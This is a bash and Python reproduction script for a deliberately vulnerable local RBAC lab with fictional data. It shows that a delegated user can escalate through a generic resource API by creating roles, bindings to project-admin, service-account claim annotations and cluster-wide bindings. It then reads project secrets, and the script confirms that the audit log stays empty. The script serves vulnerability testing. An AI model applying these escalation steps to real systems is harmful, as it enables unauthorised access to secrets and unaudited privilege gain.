#!/usr/bin/env bash
# 脆弱な構成で、権限の管理を委任された利用者が汎用の API から権限を広げられることを確かめる
# （127.0.0.1 の演習環境専用・架空データのみ）。
# 期待どおりに再現できなかった時点で、理由を表示して非0で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26020}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-deploy-rbac-lab" and d.get("seed")=="deploy-rbac-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-deploy-rbac-lab is not answering on ${BASE_URL} (not started, or another service on this port?)" >&2
  exit 1
fi

psql_su() {
  docker compose exec -T db psql -U postgres -d lab_deploy -v ON_ERROR_STOP=1 -t -A -c "$1"
}

audit_before="$(psql_su "SELECT count(*) FROM rbac_audit_logs;")"
if ! [[ "$audit_before" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read rbac_audit_logs (got '${audit_before}')" >&2
  exit 1
fi
export AUDIT_BEFORE="$audit_before"

python3 - <<'PY'
import json, os, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
ALPHA_MARKER = "DEMO-ALPHA-GIT-TOKEN-LAB-4Q7Z"
MGR_SUB, MGR_EMAIL = "sato.hanako", "sato.hanako@example.invalid"
NAMES = ("repro-secret-reader", "repro-bind-admin", "repro-promote-prod", "repro-cluster-secret-reader", "repro-cluster-bind")


def fail(msg):
    sys.exit(f"FAIL: {msg}")


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, status = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, status = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        fail(f"{method} {path}: connection error: {e}")
    try:
        return status, json.loads(raw) if raw else None
    except ValueError:
        return status, raw


def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_deploy", "-v", "ON_ERROR_STOP=1", "-t", "-A", "-c", sql],
        capture_output=True, text=True,
    )
    if p.returncode != 0:
        fail(f"psql failed: {p.stderr.strip()[-300:]}")
    return p.stdout.strip()


def mgr_reads_alpha_secrets():
    st, body = call("GET", "/api/projects/proj-alpha/secrets", "tok_mgr")
    return st == 200 and ALPHA_MARKER in json.dumps(body, ensure_ascii=False), st


# 初期状態の確認：委任先の利用者（佐藤 花子・架空）は proj-alpha の Secret を読めない
st, me = call("GET", "/api/whoami", "tok_mgr")
if st != 200 or not isinstance(me, dict) or me.get("sub") != MGR_SUB:
    fail(f"expected tok_mgr to authenticate as {MGR_SUB}, got {st} {me}")
leaked, st = mgr_reads_alpha_secrets()
used = psql("SELECT (SELECT count(*) FROM roles WHERE name LIKE 'repro-%') + (SELECT count(*) FROM bindings WHERE name LIKE 'repro-%') "
            "+ (SELECT count(*) FROM promotions WHERE name LIKE 'repro-%')")
if leaked or st != 403 or used != "0":
    fail("the lab is not in its initial state (data from a previous run). "
         "Run `docker compose down -v` and `docker compose up -d --build`, then run this script again.")
print(f"  initial state: {MGR_SUB} cannot read proj-alpha secrets (HTTP {st})")

print("=== [1] Dedicated API checks escalation and the promote verb (for contrast) ===")
st, b = call("POST", "/api/projects/proj-alpha/roles", "tok_mgr",
             {"name": "repro-dedicated-role", "rules": [{"resources": ["secrets"], "verbs": ["get", "list"]}]})
if st != 403:
    fail(f"expected the dedicated role API to refuse a role with permissions the requester lacks (403), got {st} {b}")
st, b = call("POST", "/api/projects/proj-alpha/stages/prod/promotions", "tok_mgr", {"name": "repro-dedicated-prod", "build": "build-0042"})
if st != 403:
    fail(f"expected the dedicated promotion API to refuse promotion to prod (403), got {st} {b}")
print("  dedicated API: role with secrets rules -> 403, promotion to prod -> 403")

print("=== [2] Layer 2: generic API creates a Promotion to a Stage without the promote verb ===")
st, b = call("POST", "/api/resources", "tok_mgr", {
    "kind": "Promotion", "metadata": {"name": "repro-promote-prod", "project": "proj-alpha"},
    "spec": {"stage": "prod", "build": "build-0042"}})
if st != 201:
    fail(f"expected the generic API to accept a Promotion to prod from {MGR_SUB} (201), got {st} {b}")
st, lst = call("GET", "/api/projects/proj-alpha/promotions", "tok_mgr")
rows = [p for p in (lst or {}).get("promotions", []) if p.get("name") == "repro-promote-prod"] if isinstance(lst, dict) else []
if st != 200 or not rows or rows[0].get("stage") != "prod":
    fail(f"expected repro-promote-prod to be recorded for stage prod, got {st} {lst}")
print(f"REPRODUCED Layer 2: Promotion to prod created through the generic API by {MGR_SUB} (promote is granted only for test)")

print("=== [3] Layer 1 (rules): generic API creates a Role with rules the requester does not hold ===")
st, b = call("POST", "/api/resources", "tok_mgr", {
    "kind": "Role", "metadata": {"name": "repro-secret-reader", "project": "proj-alpha"},
    "rules": [{"resources": ["secrets"], "verbs": ["get", "list"]}]})
if st != 201:
    fail(f"expected the generic API to accept a Role with secrets rules (201), got {st} {b}")
st, role = call("GET", "/api/resources/Role/repro-secret-reader?project=proj-alpha", "tok_mgr")
if st != 200 or "secrets" not in json.dumps(role):
    fail(f"expected repro-secret-reader to be stored with secrets rules, got {st} {role}")
print("REPRODUCED Layer 1 (rules): Role repro-secret-reader with secrets get/list stored (the requester holds no secrets permission)")

print("=== [4] Layer 1 (binding): generic API binds the requester to a stronger Role ===")
st, b = call("POST", "/api/resources", "tok_mgr", {
    "kind": "RoleBinding", "metadata": {"name": "repro-bind-admin", "project": "proj-alpha"},
    "roleRef": {"kind": "Role", "name": "project-admin"}, "subjects": [{"kind": "User", "name": MGR_SUB}]})
if st != 201:
    fail(f"expected the generic API to accept a RoleBinding to project-admin (201), got {st} {b}")
leaked, st = mgr_reads_alpha_secrets()
if not leaked:
    fail(f"expected {MGR_SUB} to read proj-alpha secrets after the binding, got HTTP {st}")
print(f"REPRODUCED Layer 1 (binding): {MGR_SUB} bound to project-admin and read proj-alpha secrets (fictional values)")
psql("DELETE FROM bindings WHERE name = 'repro-bind-admin'")
leaked, st = mgr_reads_alpha_secrets()
if leaked or st != 403:
    fail(f"cleanup of repro-bind-admin did not restore the initial permissions (HTTP {st})")

print("=== [5] Layer 1 (claim annotation): generic API maps the requester onto a strong ServiceAccount ===")
st, b = call("PUT", "/api/resources", "tok_mgr", {
    "kind": "ServiceAccount", "metadata": {"name": "sa-release-bot", "project": "proj-alpha",
    "annotations": {"rbac.deploy-lab.example/claim.email": MGR_EMAIL}}})
if st != 200:
    fail(f"expected the generic API to update sa-release-bot claim annotations (200), got {st} {b}")
st, me = call("GET", "/api/whoami", "tok_mgr")
if st != 200 or "proj-alpha/sa-release-bot" not in (me or {}).get("service_accounts", []):
    fail(f"expected {MGR_SUB} to be mapped to sa-release-bot, got {st} {me}")
leaked, st = mgr_reads_alpha_secrets()
if not leaked:
    fail(f"expected {MGR_SUB} to read proj-alpha secrets through sa-release-bot, got HTTP {st}")
print(f"REPRODUCED Layer 1 (claim annotation): {MGR_SUB} mapped onto sa-release-bot (bound to project-admin) and read proj-alpha secrets")
psql("UPDATE service_accounts SET annotations = '{}' WHERE project = 'proj-alpha' AND name = 'sa-release-bot'")
leaked, st = mgr_reads_alpha_secrets()
if leaked or st != 403:
    fail(f"cleanup of sa-release-bot did not restore the initial permissions (HTTP {st})")

print("=== [6] Layer 3: generic API creates cluster-wide ClusterRole / ClusterRoleBinding ===")
st, b = call("POST", "/api/resources", "tok_mgr", {
    "kind": "ClusterRole", "metadata": {"name": "repro-cluster-secret-reader"},
    "rules": [{"resources": ["secrets"], "verbs": ["get", "list"]}]})
if st != 201:
    fail(f"expected the generic API to accept a ClusterRole with secrets rules (201), got {st} {b}")
st, b = call("POST", "/api/resources", "tok_mgr", {
    "kind": "ClusterRoleBinding", "metadata": {"name": "repro-cluster-bind"},
    "roleRef": {"kind": "ClusterRole", "name": "repro-cluster-secret-reader"}, "subjects": [{"kind": "User", "name": MGR_SUB}]})
if st != 201:
    fail(f"expected the generic API to accept a ClusterRoleBinding (201), got {st} {b}")
leaked, st = mgr_reads_alpha_secrets()
if not leaked:
    fail(f"expected {MGR_SUB} to read proj-alpha secrets through the cluster-wide binding, got HTTP {st}")
print(f"REPRODUCED Layer 3: secrets rules held only in proj-beta were granted cluster-wide; {MGR_SUB} read proj-alpha secrets")

print("=== [7] Layer 4: none of these changes were recorded ===")
after = psql("SELECT count(*) FROM rbac_audit_logs")
if after != os.environ["AUDIT_BEFORE"]:
    fail(f"expected no new audit rows on the vulnerable build (before={os.environ['AUDIT_BEFORE']}, after={after})")
print("REPRODUCED Layer 4: 6 permission/promotion changes and 2 refusals, new rbac_audit_logs rows = 0")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
